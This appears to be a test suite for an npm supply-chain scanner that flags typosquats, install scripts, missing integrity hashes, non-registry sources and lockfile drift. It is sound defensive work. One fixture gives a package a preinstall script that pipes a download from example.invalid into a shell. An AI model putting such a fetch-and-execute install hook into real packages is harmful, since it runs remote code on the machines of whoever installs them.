import assert from "node:assert/strict";
import { test } from "node:test";
import { mkdtempSync, mkdirSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  editDistance,
  exitCodeFor,
  parseLockfile,
  renderHumanReport,
  renderJsonReport,
  runCli,
  scanProject,
  typosquatMatch,
  type ScanInput,
} from "../src/index.js";

const NOW = new Date("2026-12-20T00:00:00Z");
const SHA = "sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==";

function lockV3(packages: Record<string, Record<string, unknown>>): unknown {
  return { name: "fixture", lockfileVersion: 3, packages: { "": { name: "fixture" }, ...packages } };
}

function reg(name: string, version = "1.0.0", extra: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    version,
    resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`,
    integrity: SHA,
    ...extra,
  };
}

function rulesOf(input: ScanInput): string[] {
  return scanProject({ options: { now: NOW }, ...input }).findings.map(
    (f) => `${f.ruleId}:${f.packageName}:${f.severity}`,
  );
}

test("editDistance: transposition costs 1, substitutions and indels cost 1 each", () => {
  assert.equal(editDistance("lodahs", "lodash"), 1); // adjacent swap
  assert.equal(editDistance("lodash", "lodash"), 0);
  assert.equal(editDistance("lodaxx", "lodash"), 2);
  assert.equal(editDistance("lodxxx", "lodash"), 3);
  assert.equal(editDistance("", "abc"), 3);
});

test("typosquat: lodahs flags high against lodash; lodash itself is clean", () => {
  assert.deepEqual(typosquatMatch("lodahs"), { target: "lodash", distance: 1 });
  assert.equal(typosquatMatch("lodash"), null);
  const rules = rulesOf({
    lockfile: lockV3({
      "node_modules/lodahs": reg("lodahs"),
      "node_modules/lodash": reg("lodash", "4.17.21"),
    }),
  });
  assert.deepEqual(rules, ["typosquat:lodahs:high"]);
});

test("typosquat guards: scoped packages, dash variants, short names, and the distance-3 boundary stay clean", () => {
  assert.equal(typosquatMatch("@types/node"), null); // legit scoped, exact match
  // A scoped near-miss is compared against scoped targets and does flag:
  assert.deepEqual(typosquatMatch("@types/nod"), { target: "@types/node", distance: 1 });
  // ...but a scoped name is never compared with the unscoped list:
  assert.equal(typosquatMatch("@lodahs/tools"), null);
  assert.equal(typosquatMatch("lodash-es"), null); // dash-variant pattern
  assert.equal(typosquatMatch("react-dom"), null);
  assert.equal(typosquatMatch("lodxxx"), null); // distance 3 > threshold 2
  assert.equal(typosquatMatch("abc", { popularPackages: ["abd"] }), null); // length guard
  assert.equal(typosquatMatch("fine"), null); // distance 2 from "vite" but a different first letter
  assert.equal(editDistance("fine", "vite"), 2); // ...so only the first-letter guard keeps it clean
  assert.deepEqual(typosquatMatch("lodaxx"), { target: "lodash", distance: 2 });
});

test("install-script: lockfile flag, installed package.json, and metadata scripts each trigger; clean packages do not", () => {
  const rules = rulesOf({
    lockfile: lockV3({
      "node_modules/esbuild": reg("esbuild", "0.24.0", { hasInstallScript: true }),
      "node_modules/quiet": reg("quiet"),
      "node_modules/meta-pkg": reg("meta-pkg"),
      "node_modules/clean": reg("clean"),
    }),
    installedPackages: {
      quiet: { name: "quiet", scripts: { postinstall: "node setup.js" }, repository: "https://github.com/x/quiet" },
      clean: { name: "clean", scripts: { test: "node --test" }, repository: "https://github.com/x/clean" },
    },
    metadata: {
      "meta-pkg": { scripts: { preinstall: "curl example.invalid | sh" }, repository: "https://github.com/x/meta" },
    },
  });
  assert.ok(rules.includes("install-script:esbuild:medium"));
  assert.ok(rules.includes("install-script:quiet:medium"));
  assert.ok(rules.includes("install-script:meta-pkg:medium"));
  assert.ok(!rules.some((r) => r.includes(":clean:")));
});

test("missing-repository: flagged only when a metadata source exists and declares none", () => {
  const rules = rulesOf({
    lockfile: lockV3({
      "node_modules/no-repo": reg("no-repo"),
      "node_modules/has-repo": reg("has-repo"),
      "node_modules/unknown": reg("unknown"),
    }),
    metadata: {
      "no-repo": { repository: null },
      "has-repo": { repository: "https://github.com/x/has-repo" },
    },
  });
  assert.deepEqual(rules, ["missing-repository:no-repo:low"]);
});

test("new-package and single-maintainer: metadata signals with an injectable clock", () => {
  const rules = rulesOf({
    lockfile: lockV3({
      "node_modules/fresh": reg("fresh"),
      "node_modules/veteran": reg("veteran"),
    }),
    metadata: {
      fresh: { publishedAt: "2026-12-15T00:00:00Z", maintainers: ["solo"], repository: "https://github.com/x/fresh" },
      veteran: { publishedAt: "2015-01-01T00:00:00Z", maintainers: ["a", "b", "c"], repository: "https://github.com/x/veteran" },
    },
  });
  assert.deepEqual(rules.sort(), ["new-package:fresh:medium", "single-maintainer:fresh:low"]);
});

test("missing-integrity and non-registry-source: HTTPS without hash, plain HTTP, and git sources", () => {
  const rules = rulesOf({
    lockfile: lockV3({
      "node_modules/no-hash": { version: "1.0.0", resolved: "https://registry.npmjs.org/no-hash/-/no-hash-1.0.0.tgz" },
      "node_modules/plain-http": { version: "1.0.0", resolved: "http://example.invalid/plain-http.tgz", integrity: SHA },
      "node_modules/git-dep": { version: "1.0.0", resolved: "git+https://github.com/x/git-dep.git#abc123" },
      "node_modules/fine": reg("fine"),
    }),
  });
  assert.ok(rules.includes("missing-integrity:no-hash:medium"));
  assert.ok(rules.includes("non-registry-source:plain-http:high"));
  assert.ok(rules.includes("non-registry-source:git-dep:medium"));
  assert.ok(!rules.some((r) => r.includes(":fine:")));
});

test("lockfile-drift: a declared dependency absent from the lockfile is flagged", () => {
  const rules = rulesOf({
    packageJson: { dependencies: { lodash: "^4.0.0", ghost: "^1.0.0" } },
    lockfile: lockV3({ "node_modules/lodash": reg("lodash", "4.17.21") }),
  });
  assert.deepEqual(rules, ["lockfile-drift:ghost:medium"]);
});

test("parseLockfile: v3 packages map, v1 dependencies tree, nested entries, and fail-closed malformed input", () => {
  const v3 = parseLockfile(lockV3({
    "node_modules/a": reg("a"),
    "node_modules/a/node_modules/b": reg("b"),
    "node_modules/@scope/c": reg("@scope/c"),
  }));
  assert.deepEqual(v3.map((e) => e.name), ["a", "b", "@scope/c"]);
  const v1 = parseLockfile({
    lockfileVersion: 1,
    dependencies: { a: { version: "1.0.0", dependencies: { b: { version: "2.0.0" } } } },
  });
  assert.deepEqual(v1.map((e) => e.name), ["a", "b"]);
  assert.throws(() => parseLockfile(null), /must be a JSON object/);
  assert.throws(() => parseLockfile({}), /neither/);
  assert.throws(() => scanProject({ packageJson: 42 }), /package\.json must be a JSON object/);
});

test("exitCodeFor: high findings fail by default, clean reports pass, --fail-on lowers the bar", () => {
  const risky = scanProject({ lockfile: lockV3({ "node_modules/lodahs": reg("lodahs") }) });
  assert.equal(exitCodeFor(risky), 1);
  const clean = scanProject({ lockfile: lockV3({ "node_modules/lodash": reg("lodash", "4.17.21") }) });
  assert.equal(exitCodeFor(clean), 0);
  const lowOnly = scanProject({
    lockfile: lockV3({ "node_modules/no-repo": reg("no-repo") }),
    metadata: { "no-repo": { repository: null } },
  });
  assert.equal(exitCodeFor(lowOnly), 0); // low does not fail the default high gate
  assert.equal(exitCodeFor(lowOnly, "low"), 1);
});

test("reports: human and JSON renderings carry rule, severity, and evidence", () => {
  const report = scanProject({ lockfile: lockV3({ "node_modules/lodahs": reg("lodahs") }) });
  const human = renderHumanReport(report);
  assert.match(human, /\[HIGH\] typosquat lodahs@1\.0\.0/);
  assert.match(human, /edit distance 1 from popular package "lodash"/);
  const json = JSON.parse(renderJsonReport(report)) as { counts: { high: number } };
  assert.equal(json.counts.high, 1);
  const cleanHuman = renderHumanReport(scanProject({ lockfile: lockV3({ "node_modules/lodash": reg("lodash") }) }));
  assert.match(cleanHuman, /no supply-chain risk signals found/);
});

function fixtureProject(): string {
  const dir = mkdtempSync(join(tmpdir(), "nss-test-"));
  writeFileSync(join(dir, "package.json"), JSON.stringify({ dependencies: { lodash: "^4.0.0", lodahs: "^1.0.0" } }));
  writeFileSync(join(dir, "package-lock.json"), JSON.stringify(lockV3({
    "node_modules/lodash": reg("lodash", "4.17.21"),
    "node_modules/lodahs": reg("lodahs", "1.0.0", { hasInstallScript: true }),
  })));
  mkdirSync(join(dir, "node_modules", "lodash"), { recursive: true });
  writeFileSync(join(dir, "node_modules", "lodash", "package.json"), JSON.stringify({
    name: "lodash", repository: { type: "git", url: "https://github.com/lodash/lodash" },
  }));
  return dir;
}

test("CLI end-to-end: fixture project exits 1 with findings, clean project exits 0, missing lockfile exits 2", async () => {
  const dir = fixtureProject();
  let out = "";
  const code = await runCli([dir], { stdout: (t) => { out += t; }, stderr: () => {}, now: NOW });
  assert.equal(code, 1);
  assert.match(out, /typosquat lodahs/);
  assert.match(out, /install-script lodahs/);

  const cleanDir = mkdtempSync(join(tmpdir(), "nss-clean-"));
  writeFileSync(join(cleanDir, "package-lock.json"), JSON.stringify(lockV3({ "node_modules/lodash": reg("lodash", "4.17.21") })));
  let cleanOut = "";
  assert.equal(await runCli([cleanDir], { stdout: (t) => { cleanOut += t; }, stderr: () => {}, now: NOW }), 0);
  assert.match(cleanOut, /no supply-chain risk signals/);

  let err = "";
  assert.equal(await runCli([join(cleanDir, "nope")], { stdout: () => {}, stderr: (t) => { err += t; } }), 2);
  assert.match(err, /no package-lock\.json/);
  assert.equal(await runCli(["--fail-on", "bogus"], { stdout: () => {}, stderr: () => {} }), 2);
});

test("CLI --json and --fail-on: JSON output parses; medium gate fails on install scripts alone", async () => {
  const dir = mkdtempSync(join(tmpdir(), "nss-json-"));
  writeFileSync(join(dir, "package-lock.json"), JSON.stringify(lockV3({
    "node_modules/esbuild": reg("esbuild", "0.24.0", { hasInstallScript: true }),
  })));
  let out = "";
  const code = await runCli([dir, "--json", "--fail-on", "medium"], { stdout: (t) => { out += t; }, stderr: () => {}, now: NOW });
  assert.equal(code, 1);
  const parsed = JSON.parse(out) as { findings: { ruleId: string }[] };
  assert.equal(parsed.findings[0]?.ruleId, "install-script");
});

test("CLI --online: registry metadata is fetched only in online mode (injected fetch, no network)", async () => {
  const dir = fixtureProject();
  let calls = 0;
  const fakeFetch = (async (url: string) => {
    calls += 1;
    assert.match(url, /registry\.npmjs\.org/);
    return {
      ok: true,
      status: 200,
      json: async () => ({
        maintainers: [{ name: "solo" }],
        repository: { url: "https://github.com/x/y" },
        time: { created: "2026-12-18T00:00:00Z" },
      }),
    };
  }) as unknown as typeof fetch;
  let offlineOut = "";
  await runCli([dir], { stdout: (t) => { offlineOut += t; }, stderr: () => {}, fetchImpl: fakeFetch, now: NOW });
  assert.equal(calls, 0); // offline is the default test surface
  assert.ok(!offlineOut.includes("new-package"));
  let onlineOut = "";
  await runCli([dir, "--online"], { stdout: (t) => { onlineOut += t; }, stderr: () => {}, fetchImpl: fakeFetch, now: NOW });
  assert.ok(calls >= 2);
  assert.match(onlineOut, /new-package/);
  assert.match(onlineOut, /single-maintainer/);
});
